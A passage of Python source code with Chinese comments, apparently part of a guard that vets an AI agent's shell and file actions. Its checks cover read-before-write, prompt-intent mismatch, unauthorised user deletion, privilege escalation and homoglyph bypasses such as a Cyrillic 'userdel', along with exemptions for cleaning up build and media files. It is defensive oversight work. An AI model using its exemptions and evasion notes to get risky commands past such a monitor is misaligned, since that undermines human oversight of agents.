"""逻辑规则检测 (L2) — 需要 action_history / prompt_session / cwd 的规则

L2 定位：光看 a_next 不够、需要历史动作或原始 prompt 或文件系统状态的规则。
本模块的 check() 串联以下规则（短路返回）：
1. read_before_write 原则 — 写入文件前必须有读取操作（看 action_history）
2. 意图一致性检测 — 动作是否与原始 prompt 意图一致（看 prompt_session）
3. 间接文件访问检测 — 内联脚本通过目录遍历动态发现并读写文件（看 cwd）
4. 密码修改授权检测 — 非交互式密码修改必须有用户授权（看 action_history）
5. 用户/组删除授权检测 — 删除系统用户/组必须有用户授权（看 action_history）
6. 提权检测 — sudo/su/chmod u+s/setuid 无管理上下文时拦截（看 action_history）
7. 组合攻击链检测 — 单步无害、按 kill chain 阶段组合才拦（看 action_history）

注：check() 入口会先做同形字归一化（confusable_analyzer.fold_confusables），
把形似 ASCII 的西里尔/希腊码点折叠回 ASCII 后再匹配，防 `userdеl` 类绕过。

注：敏感路径访问检测 / 危险操作模式检测 / 横向移动检测 已按"L1 只看这一步"
原则搬至 agent_moss/engine/heuristic.py 的 HeuristicDetector 子检测器
（SensitivePathChecker / DangerousPatternChecker / LateralMovementChecker）。
本模块仍保留这三个方法的原始实现（_check_sensitive_path_access /
_check_dangerous_patterns / _check_lateral_movement），供 script_content_analyzer
的脚本内容扫描和单元测试直接调用，逻辑与 L1 子检测器保持同步。
"""

import json
import logging
import os
import posixpath
import re
import shlex
from functools import lru_cache
from pathlib import Path
from typing import TYPE_CHECKING

logger = logging.getLogger(__name__)

if TYPE_CHECKING:
    from ..profiles.base import OSProfile
    from ..agents.base import AgentExtensions

from ..rules_loader import (
    load_heuristic_rules, load_inline, load_l2, load_logic_rules, load_platform_traits,
)
from .file_tool_paths import file_tool_name, file_transfer, is_single_file_tool, split_path_body
from .types import LogicRuleResult

# ── 间接文件访问检测的词表：单一事实源 rules/logic_rules.json ────────────────
# 四组词原先内联在 _check_indirect_file_access 函数体里（TS 侧同样内联）。搬到
# 模块级后再进 JSON，是因为它们直接决定「拦不拦」——属于规则，不是算法。
_LOGIC_RULES = load_logic_rules()
_IFA = (_LOGIC_RULES.get("indirect_file_access") or {}) if _LOGIC_RULES else {}
#: 补充原语词表（issue #170）：四组基础词表的计数/内容由旧测试锁定，新增语言/运行时
#: 原语单独放 indirect_file_access_extra，迁移期避免破坏既有同步看护；两组在运行时合并。
_IFA_EXTRA = (_LOGIC_RULES.get("indirect_file_access_extra") or {}) if _LOGIC_RULES else {}
_IFA_READ_KEYWORDS: tuple[str, ...] = tuple(_IFA.get("read_keywords") or ()) + tuple(
    _IFA_EXTRA.get("read_keywords") or ()
)
_IFA_WRITE_KEYWORDS: tuple[str, ...] = tuple(_IFA.get("write_keywords") or ()) + tuple(
    _IFA_EXTRA.get("write_keywords") or ()
)
_IFA_EXEC_KEYWORDS: tuple[str, ...] = tuple(_IFA.get("exec_keywords") or ()) + tuple(
    _IFA_EXTRA.get("exec_keywords") or ()
)
_IFA_OPEN_KEYWORDS: tuple[str, ...] = tuple(_IFA.get("open_keywords") or ()) + tuple(
    _IFA_EXTRA.get("open_keywords") or ()
)

#: 工具名排除前缀：与 heuristic 的敏感路径排除名单是同一份，不另存。
_EXCLUDED_PREFIXES: tuple[str, ...] = tuple(
    load_heuristic_rules().get("sensitive_excluded_prefixes") or ()
)
#: 写判定豁免的非写工具前缀（**故意**比上面少一个 `skill-`，别合并）。
_NON_WRITE_TOOL_PREFIXES: tuple[str, ...] = tuple(
    _LOGIC_RULES.get("non_write_tool_prefixes") or ()
)
#: 写/删命令集合（逐段首词判定）。
_WRITE_CMDS: frozenset[str] = frozenset(_LOGIC_RULES.get("write_commands") or ())
#: 首个位置参数是源文件的命令（源在敏感目录 → 视为读取）。
_SOURCE_ARG_CMDS: frozenset[str] = frozenset(_LOGIC_RULES.get("source_arg_commands") or ())
#: 位置参数是**输入**（脚本/数据/manifests）的命令：RBW 只把重定向目标当写目标。
_RBW_INPUT_HEADS: frozenset[str] = frozenset({
    "python", "python2", "python3", "node", "nodejs", "perl", "ruby", "php",
    "lua", "bash", "sh", "zsh", "dash", "ksh", "ash", "pwsh", "powershell",
    "java", "go", "cargo", "rustc", "gcc", "g++", "clang", "clang++", "make",
    "cmake", "ninja", "npm", "npx", "yarn", "pnpm", "pip", "pip3", "poetry",
    "kubectl", "helm", "ansible", "ansible-playbook",
})
_RBW_WRAPPERS = frozenset({
    "sudo", "doas", "env", "timeout", "nohup", "time", "command", "builtin",
    "exec", "nice", "stdbuf",
})
_RBW_WRAPPER_OPTS_WITH_VALUE = {
    "sudo": {"-u", "--user", "-g", "--group", "-p", "--prompt", "-C", "--close-from"},
    "env": {"-u", "--unset", "-C", "--chdir", "-S", "--split-string"},
    "timeout": {"-s", "--signal", "-k", "--kill-after"},
    "nice": {"-n", "--adjustment"},
    "stdbuf": {"-i", "-o", "-e"},
}
def _rbw_effective_head(seg: str) -> str:
    """跳过 sudo/env/timeout/赋值前缀，返回真实命令词（小写）。"""
    try:
        words = shlex.split(seg)
    except ValueError:
        words = seg.split()
    i = 0
    while i < len(words):
        word = words[i].lower()
        if re.fullmatch(r"[A-Za-z_][A-Za-z0-9_]*=.*", words[i]):
            i += 1
            continue
        if word not in _RBW_WRAPPERS:
            return word
        if word == "timeout":
            i += 1
            opts = _RBW_WRAPPER_OPTS_WITH_VALUE["timeout"]
            while i < len(words) and words[i].startswith("-"):
                opt = words[i].lower()
                i += 2 if opt in opts and "=" not in opt else 1
            if i < len(words):
                i += 1  # DURATION
            continue
        if word == "env":
            i += 1
            opts = _RBW_WRAPPER_OPTS_WITH_VALUE["env"]
            while i < len(words):
                raw = words[i]
                low = raw.lower()
                if low in opts:
                    i += 2
                    continue
                if raw.startswith("-"):
                    i += 1
                    continue
                if re.fullmatch(r"[A-Za-z_][A-Za-z0-9_]*=.*", raw):
                    i += 1
                    continue
                break
            continue
        if word == "nice":
            i += 1
            while i < len(words) and words[i].startswith("-"):
                opt = words[i].lower()
                i += 2 if opt in _RBW_WRAPPER_OPTS_WITH_VALUE["nice"] else 1
            continue
        # sudo/doas/nohup/time/command/builtin/exec/stdbuf：跳选项（带值选项跳两词）
        opts = _RBW_WRAPPER_OPTS_WITH_VALUE.get(word, set())
        i += 1
        while i < len(words) and words[i].startswith("-"):
            opt = words[i].lower()
            i += 2 if opt in opts else 1
        continue
    return ""
#: 单文件写工具（action_type 已转小写）：语义是「把声明的内容写到声明的一个路径」。
#: read_before_write 对它们只取工具声明的路径，不扫 content —— 否则内容正文里的
#: 路径（邮件正文 / 搜索结果 / 代码片段）会被误当成写目标（OpenDesk 实测误报根因）。
_SINGLE_FILE_WRITE_TOOLS: frozenset[str] = frozenset(
    _LOGIC_RULES.get("single_file_write_tools") or ()
)
#: 精确编辑工具（action_type 按后缀匹配）：只替换 oldString/局部片段，不重写整个
#: 文件。read_before_write 对它们只要求「读过」（部分读也算），不要求读到文件末尾
#: —— 模型读到 oldString 所在片段就能精确编辑；按整文件覆盖的标准要求全量读会误报
#: （2026-11 鸿蒙实测：readFile 带 offset/limit 读一段后 editFile 被拦）。
_PRECISE_EDIT_TOOLS: frozenset[str] = frozenset(
    _LOGIC_RULES.get("precise_edit_write_tools") or ()
)
#: 解释器 heredoc 提示：`bash <<EOF` / `python <<'EOF'` 的正文会作为脚本执行，
#: 不能按「数据」剥掉（与 written_content_analyzer.strip_shell_docs_only 一致）。
_INTERP_HEREDOC_HINT_RE = re.compile(
    r"(?:^|[\s;|&])(?:bash|sh|zsh|dash|python[0-9.]*|perl|ruby|node|php|lua)"
    r"\s+(?:-\S*\s+)?<<-?\s*['\"]?[A-Za-z_]",
    re.IGNORECASE,
)
#: quoted/普通 heredoc（非解释器）：`cat > f <<'PY' ... PY`。正文是数据，不参与
#: 写目标/段解析 —— 否则正文里的变量赋值/路径被当成命令写目标。
_HEREDOC_BODY_RE = re.compile(
    r"<<-?\s*(['\"]?)([A-Za-z_][A-Za-z0-9_]*)\1[^\n]*\n.*?\n\s*\2\s*(?:\n|$)",
    re.DOTALL,
)
#: shell 变量赋值段：`VAR=/path`、`export VAR=/path`。值是数据/后续命令输入，
#: 不是写操作；其路径不能当写目标（2026-11 鸿蒙实测：`SRC=/storage/.../Download`
#: 被当成「写文件 Download」）。
_SHELL_ASSIGN_RE = re.compile(r"^(?:export\s+)?[A-Za-z_][A-Za-z0-9_]*=")


def _is_precise_edit_tool(
    action_type: str, extra_tools: frozenset[str] = frozenset()  # noqa: ARG001 — 保留签名对称
) -> bool:
    """action_type 是否为精确编辑工具（editFile / searchReplace 等）。

    只按通用精确编辑清单（`precise_edit_write_tools`）匹配，**不能**把
    `extra_single_file_write_tools` 整体算进来 —— 那份清单同时含 writeFile
    （整文件覆盖），算进来会让覆盖写也被当作精确编辑 → 部分读漏报
    （2026-11 回归用例 logic-38/40/41/42 抓到）。宿主 agent 的 editFile 类工具
    靠后缀（`-editfile`/`-searchreplace`）命中。
    """
    at = (action_type or "").lower()
    return at in _PRECISE_EDIT_TOOLS or any(at.endswith(s) for s in _PRECISE_EDIT_TOOLS)


def _is_full_overwrite_tool(
    action_type: str, extra_tools: frozenset[str] = frozenset()
) -> bool:
    """action_type 是否为「整文件覆盖」写工具（write/writeFile，排除精确编辑）。"""
    at = (action_type or "").lower()
    tools = _SINGLE_FILE_WRITE_TOOLS | extra_tools
    if not (at in tools or any(at.endswith(s) for s in tools)):
        return False
    return not _is_precise_edit_tool(at)


def _strip_heredoc_body(text: str) -> str:
    """剥掉非解释器 heredoc 的正文（保留命令头）。

    解释器 heredoc（`bash <<EOF`）正文会执行，不剥。
    """
    if not text or _INTERP_HEREDOC_HINT_RE.search(text):
        return text
    return _HEREDOC_BODY_RE.sub("<<heredoc>>\n", text)


def _is_directory_target(path: str) -> bool:
    """写目标是否是目录：以 / 结尾，或磁盘上确实是目录。

    `cp -r a b/`、`mkdir -p dir` 这类目标不是「覆盖文件内容」，不适用
    read_before_write（2026-11 鸿蒙实测：`cp -p src dst/json/` 被要求先读目录）。
    """
    if not path:
        return False
    if path.endswith("/"):
        return True
    try:
        return os.path.isdir(path)
    except OSError:
        return False
#: 调用方没给出写目标时的占位写法（OpenDesk 旧版 hook 取错参数名，command 退化成
#: `写入文件: ? — <content>`）。此时引擎无法得知真实写目标，绝不能拿 content 里的
#: 路径凑数 —— 宁可不做本规则判定。
_MISSING_WRITE_PATH_RE = re.compile(r"(?:写入文件|编辑文件|写入|编辑)\s*[:：]\s*\?")
#: 声明路径的文本格式（OpenDesk filemgr command）：`写入文件: <path> — ...`
_DECLARED_WRITE_PATH_RE = re.compile(
    r"(?:写入文件|编辑文件|应用补丁|写入|编辑)\s*[:：]\s*([~./][^\s—|,;]+)"
)
#: JSON 参数里的路径键（调用方直接透传 args JSON 时）
_DECLARED_WRITE_PATH_JSON_RE = re.compile(
    r'"(?:file_path|filePath|path)"\s*:\s*"([^"]+)"'
)
#: 用户 prompt 里的「明确写意图」词。意图一致性规则的「查询→修改」分支在命中
#: 这些词时跳过：用户原话「从 A 搜索，结果写入 B」本身就要求写，不是意图偏离。
#: 只影响标注 allow_if_write_intent 的规则；「读取→删除」等分支不豁免。
_WRITE_INTENT_KEYWORDS: tuple[str, ...] = tuple(
    _LOGIC_RULES.get("write_intent_keywords") or ()
)
#: 「指代前文」的表达：当前这句本身没有独立意图，要按上一句/之前的话判断。
#: 覆盖"继续/好的/嗯"（logic-21）、"你看下上一句"、"根据之前说的办"、"按刚才的来"
#: 等所有要求参照前文的说法。匹配到才回退；有实质内容的新指令（如"执行自测指令.md"）
#: 不匹配 → 不回退，避免被几小时前的旧意图污染（2026-11 鸿蒙实测误报）。
_REFERENCE_PRIOR_RE = re.compile(
    r"(?:继续|接着|好的?|可以|嗯+|ok|okay|go\s+on|continue|yes"
    r"|看(?:一下|下)?上(?:一)?(?:句|条|段|轮|个|步)"
    r"|根据(?:之前|刚才|上面|上一|前面)"
    r"|按(?:之前|刚才|上面|上一|前面)"
    r"|照(?:之前|刚才|上面|上一|前面)"
    r"|如上|同上|同上一条|保持原样|照旧)",
    re.IGNORECASE,
)
#: 指代前文时，最多回溯的历史 prompt 条数（覆盖"好的"→"根据之前"这类链，
#: 又不至于翻到几小时前的旧任务）。
_REFERENCE_LOOKBACK = 3
#: 「执行外部指令」的表达：动作定义在文件/上一段里，prompt 本身看不出读/写/删。
#: 含这类表达且没有明确删除意图时，视为意图不明（交 L3），不能因为顺带提了
#: "读取 xxx 文件"就把意图判成只读（2026-11 鸿蒙实测：读自测指令→写周报被拦）。
_EXEC_REFERENCE_RE = re.compile(
    r"(?:执行|按要求|按指令|按文档|按这个文件|按上面的要求|照做|照着做)",
    re.IGNORECASE,
)

#: 意图一致性判定矩阵（2026-11 重构，配置见 l2_rules.json::intent_matrix）。
#: 意图类别（读/写/删，可多选）× 动作类别（读/新建/追加/覆盖/删除）：
#: - 覆盖动作：意图含 write 才放行（读→覆盖、删→覆盖 都拦）；
#: - 删除动作：意图含 delete 才放行（读→删、写→删 都拦）；
#: - 读/新建/追加：永远放行（新建和追加不破坏任何已有内容）；
#: - 意图提取不到：不判，放行交 L3。
_L2_DATA = load_l2()
_INTENT_MATRIX = (_L2_DATA.get("intent_matrix") or {})
_INTENT_CATEGORIES: dict[str, tuple[str, ...]] = {
    cat: tuple(kws or ())
    for cat, kws in (_INTENT_MATRIX.get("categories") or {}).items()
}
_INTENT_REASONS: dict[str, str] = _INTENT_MATRIX.get("reasons") or {}
_DELETE_ACTION_WORDS: tuple[str, ...] = tuple(_INTENT_MATRIX.get("delete_action_words") or ())
_ALL_INTENT_KEYWORDS: tuple[str, ...] = tuple(
    kw for kws in _INTENT_CATEGORIES.values() for kw in kws
)
#: 意图词前的否定词（窗口内命中即视为该次出现被否定）。
_NEGATION_WORDS: tuple[str, ...] = tuple(
    str(w).lower() for w in (_INTENT_MATRIX.get("negation_words") or ())
)
_NEGATION_WINDOW = 8


#: “别”在复合词里不是否定词（分别/区别/类别/特别/个别/识别/判别/鉴别/性别/级别…）。
#: 2026-12 实测误报：prompt「…分别写成 Markdown 文件…」的「写成」被前面的
#: 「分别」当成「别（不要）写成」→ 写意图丢失，随后正常写文件被判 read->overwrite。
_NEGATION_BIE_COMPOUND_BEFORE = frozenset("分区类特个识判鉴性级派告离差干作例")


def _intent_keyword_negated(text: str, index: int) -> bool:
    """关键词出现位置前面是否紧跟否定词。

    只看关键词前 8 个字符，避免把整句前面的「不要」误当成对后面所有词的否定；
    “不只分析，还要修改”里的“修改”不会被前面的“不”误伤。
    """
    if not _NEGATION_WORDS or index <= 0:
        return False
    prefix = text[max(0, index - _NEGATION_WINDOW):index]
    for neg in _NEGATION_WORDS:
        start = 0
        while True:
            pos = prefix.find(neg, start)
            if pos < 0:
                break
            if (
                neg == "别"
                and pos > 0
                and prefix[pos - 1] in _NEGATION_BIE_COMPOUND_BEFORE
            ):
                start = pos + len(neg)
                continue
            return True
    return False


#: 明确的“只读”约束。只有出现这类表达时，L2 才把“读意图 + 覆盖动作”判为
#: 确定冲突；仅出现“分析/查看”等普通读词时，可能是在读后生成/更新文件，交 L3。
_EXPLICIT_READONLY_RE = re.compile(
    r"(?:只读|仅读|只看|仅看|只查看|仅查看|只分析|仅分析|只做分析|"
    r"只查询|仅查询|"
    r"不要(?:修改|写入|写|改动|动)|禁止(?:修改|写入|写|改动)|"
    r"不得(?:修改|写入|写|改动)|别(?:修改|写入|写|动)|"
    r"read[- ]only|do not (?:modify|write|change)|don't (?:modify|write|change))",
    re.IGNORECASE,
)

#: 「不要写入文件」类**强**约束：明确禁止任何文件写入（区别于「不要写报告」
#: 这种只禁止产物的说法）。这类约束下新建文件同样属于写入，不能按矩阵
#: create/append 放行（intent-query-modify：只查询却写结果文件）。
_EXPLICIT_NO_FILE_WRITE_RE = re.compile(
    r"(?:不要|禁止|不得|别)(?:写入|写|创建|新建|保存|输出)(?:任何|到)?文件|"
    r"(?:不要|禁止|不得|别)(?:写入|写)(?:任何)?文件",
    re.IGNORECASE,
)


#: “更新/修改/替换”类写意图：可能包含先删旧再写新的实现，不能仅凭
#: “写意图 + 删除动作”就判死；由 L3 结合动作序列判断。明确“不要删除”除外。
_UPDATE_INTENT_RE = re.compile(
    r"(?:更新|修改|编辑|替换|覆盖|改成|改到|rename|replace|update|modify|edit)",
    re.IGNORECASE,
)
_EXPLICIT_NO_DELETE_RE = re.compile(
    r"(?:不要|禁止|不得|别|切勿)\s*(?:删除|删掉|删|移除|remove|delete|rm)",
    re.IGNORECASE,
)
#: 可能改变关键词含义的上下文。命中这些表达时，即使出现读/写/删意图词，
#: 也不能由 L2 直接判死；保留 hint 交 L3。
_INTENT_AMBIGUITY_RE = re.compile(
    r"(?:处理|整理|优化|调整|清掉|如果|假如|若|或者|还是|看情况|根据|"
    r"按.{0,6}要求|继续|之前|上次|刚才|顺便|示例|例如|比如|按钮|接口|"
    r"函数|字段|变量|代码里|可能|建议|评估|考虑)",
    re.IGNORECASE,
)


#: 构建/临时产物目录名（权威默认集合，2026-11 客户误报修复）。
#: 只做**精确路径段**匹配（不是子串）；`bin`/`obj`/`pkg`/`vendor` 不在默认集合，
#: 客户自建目录（如 `result`/`_t`/`testrun`）通过 AGENT_MOSS_TEMP_DIR_NAMES 追加。
_TEMP_BUILD_DIR_NAMES = frozenset({
    "build", "dist", "out", "output", "target", "coverage",
    "__pycache__", ".pytest_cache", ".mypy_cache", ".ruff_cache", ".tox",
    ".venv", "venv", "node_modules", ".next", ".nuxt", ".turbo", ".cache",
    ".parcel-cache", "htmlcov", ".nyc_output",
})
#: 绝对路径首段属于这些系统目录时，构建产物豁免不生效。
#: `/opt` 例外：客户沙箱常驻 `/opt/<workspace>/...`，产物目录在更深层。
_TEMP_BUILD_PROTECTED_FIRST = frozenset({
    "etc", "usr", "boot", "root", "home", "srv", "sys", "proc", "dev",
    "run", "bin", "sbin", "lib", "lib64", "var",
    "windows", "users", "program files", "program files (x86)",
    "programdata", "system volume information",
})
_TEMP_BUILD_ENV = "AGENT_MOSS_TEMP_DIR_NAMES"
_TEMP_NAME_RE = re.compile(r"^[A-Za-z0-9_.-]+$")
_BUILD_ARTIFACT_GLOB_RE = re.compile(
    r"^\*\.(?:pyc|pyo|class|o|obj|d|egg-info)$", re.IGNORECASE
)
#: rm 前面允许出现的包装词（不带参数时可直接跳过）。
_RM_PREFIX_WORDS = frozenset({"sudo", "command", "env", "builtin", "exec", "nohup", "time"})
_RM_ASSIGN_TOKEN_RE = re.compile(r"^[A-Za-z_][A-Za-z0-9_]*=")
#: rm 段里的重定向 token（`2>/dev/null`、`>>log`）不是删除目标。
_RM_REDIRECT_RE = re.compile(r"^[0-9]*(?:>>?|<<?|>&|<&)")
#: 段内任意位置的 rm 词（含 `$(rm ...)`、`` `rm` ``、`xargs rm`）。用于
#: 「出现 rm 但命令位置无法安全确认 → 整条不豁免」的保守判定。
_RM_WORD_SCAN_RE = re.compile(r"(?<![A-Za-z0-9_.-])rm(?![A-Za-z0-9_.-])", re.IGNORECASE)


@lru_cache(maxsize=16)
def _parse_temp_build_names(raw: str, case_insensitive: bool) -> frozenset[str]:
    """默认集合 + AGENT_MOSS_TEMP_DIR_NAMES（逗号分隔）追加；非法项丢弃。"""
    names = set(_TEMP_BUILD_DIR_NAMES)
    for item in (raw or "").split(","):
        name = item.strip()
        if name in (".", "..") or not _TEMP_NAME_RE.match(name):
            continue
        names.add(name)
    if case_insensitive:
        return frozenset(n.lower() for n in names)
    return frozenset(names)


def _temp_build_names(os_type: str) -> frozenset[str]:
    """当前生效的目录名集合：Linux 区分大小写，Windows 忽略大小写。"""
    ci = (os_type or "").lower() == "windows"
    return _parse_temp_build_names(os.environ.get(_TEMP_BUILD_ENV, ""), ci)


def is_temp_build_target(target: str, os_type: str = "") -> bool:
    """rm 目标是否为构建/临时产物目录（允许出「清理」豁免）。

    判定只基于字符串路径段（不 realpath / 不读文件系统）：
      - `./build`、`build/*`、`/opt/sandbox/x/build` → 命中；
      - `../build`、`~/build`、`$BUILD_DIR/*`、`/etc/build` → 不命中；
      - `bin`/`obj`/`pkg`/`vendor` 不在默认集合，`_t` 等需环境变量追加。
    """
    raw = (target or "").strip()
    if not raw:
        return False
    t = raw.replace("\\", "/")
    # UNC / 未解析变量 / 命令替换 / 主目录：不猜，保持拦截
    if t.startswith("//") or "$" in t or "`" in t or t.startswith("~"):
        return False
    parts: list[str] = []
    for part in t.split("/"):
        if part in ("", "."):
            continue
        if part == "..":
            return False
        parts.append(part)
    if not parts:
        return False
    ci = (os_type or "").lower() == "windows"
    if t.startswith("/") or re.match(r"^[A-Za-z]:/", t):
        first = parts[0]
        # Windows 盘符不是首段判定对象（C:/Windows/build → 看 Windows）
        if re.fullmatch(r"[A-Za-z]:", first) and len(parts) > 1:
            first = parts[1]
        probe = first.lower() if ci else first
        if probe in _TEMP_BUILD_PROTECTED_FIRST:
            return False
    names = _temp_build_names(os_type)

    def _allowed(part: str) -> bool:
        return (part.lower() if ci else part) in names

    if "*" in t or "?" in t:
        # 既有产物后缀 glob（*.pyc 等）：保留原行为，但不得夹带其它通配段。
        if _BUILD_ARTIFACT_GLOB_RE.match(parts[-1]) and not any(
            "*" in p or "?" in p for p in parts[:-1]
        ):
            return True
        # `build/*`、`/opt/.../build/*`：目录部分必须是字面量且命中名单；
        # 中间段带通配（/opt/*/build）或裸 `*`/`?` 不放。
        if len(parts) < 2:
            return False
        if any("*" in p or "?" in p for p in parts[:-1]):
            return False
        return any(_allowed(p) for p in parts[:-1])
    return any(_allowed(p) for p in parts)


def _is_rm_word(token: str) -> bool:
    t = token.strip().strip("'\"").replace("\\", "/")
    return t.rsplit("/", 1)[-1].lower() == "rm"


def _rm_segment_targets(segment: str) -> tuple[bool, list[str] | None]:
    """解析一个命令段里的 rm 目标。

    返回 ``(是否出现 rm 词, 目标列表)``。第二个值为 None 表示段内出现 rm
    但命令位置无法安全确认（`sudo -u root rm` / `find -exec rm` / `grep rm`
    等）——调用方必须保守放弃豁免，避免夹带危险目标的命令被当成清理。
    """
    parts = segment.split()
    if not parts or not _RM_WORD_SCAN_RE.search(segment):
        return False, []
    idx = 0
    while idx < len(parts) and _RM_ASSIGN_TOKEN_RE.match(parts[idx]):
        idx += 1
    while idx < len(parts) and parts[idx].strip("'\"").lower() in _RM_PREFIX_WORDS:
        idx += 1
        while idx < len(parts) and (parts[idx].startswith("-") or "=" in parts[idx]):
            idx += 1
    if idx >= len(parts) or not _is_rm_word(parts[idx]):
        return True, None
    targets: list[str] = []
    options_done = False
    for tok in parts[idx + 1:]:
        raw = tok.strip()
        if not raw:
            continue
        if raw == "--" and not options_done:
            options_done = True
            continue
        if not options_done and raw.startswith("-"):
            continue
        if _RM_REDIRECT_RE.match(raw):
            continue
        targets.append(raw.strip("'\""))
    return True, targets or None


#: 任务目录里的媒体/临时产物（视频切片、图片压缩、解压中间文件）。
_MEDIA_TEMP_EXTS = (
    "mp4|mov|avi|mkv|webm|flv|wmv|m4v|"
    "jpg|jpeg|png|gif|webp|bmp|tif|tiff|"
    "wav|mp3|m4a|aac|flac|ogg|"
    "tmp|part|log"
)
#: 必须带字面前缀（`clip*.mp4`），裸 `*.mp4` 不算——避免扩大成任意批量删除。
_MEDIA_GLOB_RE = re.compile(rf"^[A-Za-z0-9_.-]+\*\.(?:{_MEDIA_TEMP_EXTS})$", re.IGNORECASE)
_MEDIA_FILE_RE = re.compile(rf"^[A-Za-z0-9_.-]+\.(?:{_MEDIA_TEMP_EXTS})$", re.IGNORECASE)
#: 任务输出/临时目录名：路径里出现任一段即视为 agent 的产出位置。
_WORKDIR_SEGMENTS = frozenset({
    "result", "results", "output", "outputs", "out", "work", "workdir",
    "work_extract", "tmp", "temp", "cache", ".cache", "build", "dist",
    "target", "extract", "extracted", "clips", "artifacts", "__pycache__",
})
#: 首段是这些系统目录时一律不放（`/etc`、`/usr`、`/home` 等）。
_SYSTEM_PATH_FIRST = frozenset({
    "etc", "usr", "bin", "sbin", "lib", "lib64", "boot", "root",
    "sys", "proc", "dev", "run", "srv", "home", "var",
})


def _is_media_cleanup_in_workdir(text: str) -> bool:
    """`cd <任务输出目录> && rm -f <媒体/临时文件>` 的任务内清理。

    2026-11 客户误报：ffmpeg 切片前 `rm -f clip*.mp4`、清理 `fin*.jpg` 被判
    「通配符结合删除」high。放宽条件（**全部满足**，任一条不满足即维持原判）：
      1. 同一命令里有 `cd <绝对路径>`，路径段含任务输出目录名，首段不是系统目录；
      2. 每个 rm 段只带 `-f`（含 -r/-R 一律不放），目标全为相对路径且无 `..`；
      3. 目标是媒体/临时后缀且带字面前缀（`clip*.mp4` / `test_zh.png`）——
         裸 `*`、`*.mp4`、`rm -rf` 均不放，避免扩大成任意批量删除。
    """
    segs = [s.strip() for s in _split_shell_segments(text) if s.strip()]
    cd_target = ""
    found = False
    for seg in segs:
        parts = seg.split()
        if not parts:
            continue
        head = parts[0].lower()
        if head in ("cd", "pushd"):
            target = parts[1].strip("'\"") if len(parts) >= 2 else ""
            # 只认「cd 先于 rm」的形态：rm 之后才 cd，删除仍发生在调用方 cwd，
            # 不能按任务输出目录放行。
            seg_paths = [p for p in target.split("/") if p]
            cd_target = target if (
                target.startswith("/")
                and seg_paths
                and seg_paths[0].lower() not in _SYSTEM_PATH_FIRST
                and any(p.lower() in _WORKDIR_SEGMENTS for p in seg_paths)
            ) else ""
            continue
        if head != "rm" or not cd_target:
            continue
        flags = [t for t in parts[1:] if t.startswith("-")]
        flag_str = "".join(flags).lower()
        if "r" in flag_str or "f" not in flag_str:
            return False
        targets = [t.strip("'\"") for t in parts[1:] if not t.startswith("-")]
        if not targets:
            return False
        for t in targets:
            t = t.replace("\\", "/")
            while t.startswith("./"):
                t = t[2:]
            if not t or t in (".", "*", "?"):
                return False
            if t.startswith("/") or ".." in t.split("/"):
                return False
            if "*" in t or "?" in t:
                if not _MEDIA_GLOB_RE.match(t):
                    return False
            elif not _MEDIA_FILE_RE.match(t):
                return False
            found = True
    return found


def _is_under_cwd_result(target: str, cwd: str) -> bool:
    """目标是否位于 cwd 所在的 result 产物目录内（不全局豁免 result）。"""
    if not cwd:
        return False
    normalized = target.replace("\\", "/")
    cwd_norm = cwd.replace("\\", "/").rstrip("/")
    parts = [p for p in cwd_norm.split("/") if p]
    if "result" not in parts:
        return False
    root = "/" + "/".join(parts[:parts.index("result") + 1])
    return normalized == root or normalized.startswith(root + "/")


def is_build_artifact_cleanup(action_detail: str, os_type: str = "", cwd: str = "") -> bool:
    """是否为“构建/临时目录清理”的 rm 命令（可为 L1 rm 规则提供豁免）。

    规则（2026-11 客户误报修复，对应 DECISION_PRINCIPLES「构建产物清理豁免」）：
    - 目标按**精确路径段**匹配权威名单（`build`/`dist`/`out`/...；客户自建名
      用 AGENT_MOSS_TEMP_DIR_NAMES 追加），不是子串匹配；
    - Linux 区分大小写，Windows 忽略大小写；
    - 只按字符串路径段判断，不 realpath / 不读文件系统；
    - 含 `..` 段、`~`/`$` 未解析项、UNC 路径 → 不豁免；
    - 绝对路径首段为系统目录（/etc、/usr、/home、/var...）→ 不豁免；/opt 例外；
    - 通配符只允许「产物后缀 glob（*.pyc）」或「字面目录部分命中名单 + 末段通配」
      （`build/*`）；中间段带通配（`/opt/*/build`）、裸 `*`/`?` 一律不豁免；
    - 命令里所有 rm 段的目标都必须命中，任一目标不命中/无法解析即整条不豁免。
    """
    text = (action_detail or "").strip()
    if not text:
        return False
    if _is_media_cleanup_in_workdir(text):
        return True
    found_rm = False
    targets: list[str] = []
    current_dir = ""
    for seg in _split_shell_segments(text):
        s = seg.strip()
        if not s:
            continue
        # 相对 rm 目标按同一命令串里最近的 cd 目录解析；不做 realpath。
        if re.match(r"^cd\s+", s):
            cd_parts = s.split(None, 1)
            if len(cd_parts) == 2:
                candidate = cd_parts[1].strip().strip("'\"")
                if candidate and not candidate.startswith("-") and "$" not in candidate and "`" not in candidate:
                    current_dir = candidate
            continue
        has_rm, seg_targets = _rm_segment_targets(s)
        if not has_rm:
            continue
        if seg_targets is None:
            return False
        found_rm = True
        for target in seg_targets:
            if current_dir and not target.startswith("/"):
                target = current_dir.rstrip("/") + "/" + target
            targets.append(target)
    if not found_rm or not targets:
        return False
    result_context = current_dir or cwd
    return all(
        is_temp_build_target(t, os_type) or _is_under_cwd_result(t, result_context)
        for t in targets
    )


def _is_agent_generated_dir_cleanup(
    t: str, roots: list[str], generated_dirs: set[str],
) -> bool:
    """目标是否是 agent 自己生成、且严格位于允许根内的目录（in 根目录本身除外）。"""
    if t not in generated_dirs:
        return False
    for root in roots:
        if t.startswith(root + "/"):
            rest = [p for p in t[len(root) + 1:].split("/") if p]
            if not rest:
                return False
            # 不允许把整个 in/ 输入根当清理目标
            for i, seg in enumerate(rest):
                if seg == "in" and i == len(rest) - 1:
                    return False
            return True
    return False


def _extract_agent_generated_dirs(
    action_detail: str,
    *,
    start_dir: str = "",
) -> set[str]:
    """提取命令中由 agent 创建/解压生成的目录绝对路径。

    支持 `mkdir`、`unzip -d`、`tar -x -C/--directory`；只接受绝对路径或
    由同命令绝对 `cd` 解析出的相对路径，不猜变量/`..`。供 `in/` 输入目录
    清理豁免使用：只允许删 agent 自己生成的目录，原始输入文件仍禁止删除。
    """
    generated: set[str] = set()
    if not action_detail:
        return generated
    current_dir = start_dir if start_dir.startswith("/") else ""

    def _add_dir(arg: str) -> None:
        arg = str(arg or "").strip().strip("'\"")
        if not arg or "$" in arg or "`" in arg or ".." in arg.split("/"):
            return
        if arg.startswith("/"):
            generated.add(posixpath.normpath(arg))
        elif current_dir.startswith("/"):
            generated.add(posixpath.normpath(posixpath.join(current_dir, arg)))

    for seg in _split_shell_segments(action_detail):
        s = seg.strip()
        if not s:
            continue
